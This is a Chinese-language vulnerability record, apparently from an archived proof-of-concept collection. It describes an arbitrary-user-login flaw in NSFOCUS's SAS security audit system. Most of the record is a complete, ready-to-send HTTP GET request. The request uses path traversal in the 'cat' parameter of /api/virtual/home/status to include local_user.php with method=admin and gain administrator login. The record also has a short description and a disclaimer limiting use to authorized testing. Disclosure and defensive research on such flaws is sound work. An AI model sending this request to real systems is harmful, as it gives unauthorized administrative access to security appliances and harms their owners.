---
title: 绿盟安全审计系统SAS /api/virtual/home/status 任意用户登录漏洞
cve: ''
severity: 高危
type: 逻辑漏洞
vendor: 绿盟
product: 绿盟 安全 审计 系统SAS
published: '2023-02-02'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/04fd21de-1aa2-4f36-810f-8e6a83bba50a
biupoc_url: https://poc.biu.life/ti/WU6XhbWULIu8io54t267ZrSGsVNFV15eyYZQqO8dZVLcbAASKk3OCqzYMTj4sVWVZHZ9JNUnKBE9L1VyEMY-Te6cQA9wVQefJQLHgy4jlKkh2tyTb7p4gxzj5CCvYCgqY11wWDdbydc
references: []
---

# 绿盟安全审计系统SAS /api/virtual/home/status 任意用户登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WU6XhbWULIu8io54t267ZrSGsVNFV15eyYZQqO8dZVLcbAASKk3OCqzYMTj4sVWVZHZ9JNUnKBE9L1VyEMY-Te6cQA9wVQefJQLHgy4jlKkh2tyTb7p4gxzj5CCvYCgqY11wWDdbydc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：逻辑漏洞
- **影响产品**：绿盟 安全 审计 系统SAS
- **收录日期**：2023-02-02
- **PoC 状态**：Public

## 描述

绿盟堡垒机存在任意用户登录漏洞，攻击者通过漏洞包含 www/local_user.php 实现任意⽤户登录

## PoC

```http
GET /api/virtual/home/status?cat=../../../../../../../../../../../../../../usr/local/nsfocus/web/apache2/www/local_user.php&method=admin HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2023/2023_绿盟安全审计系统sas-api-virtual-home-status-任意用户登录漏洞.http`](../../pocs/2023/2023_绿盟安全审计系统sas-api-virtual-home-status-任意用户登录漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/04fd21de-1aa2-4f36-810f-8e6a83bba50a
- 无
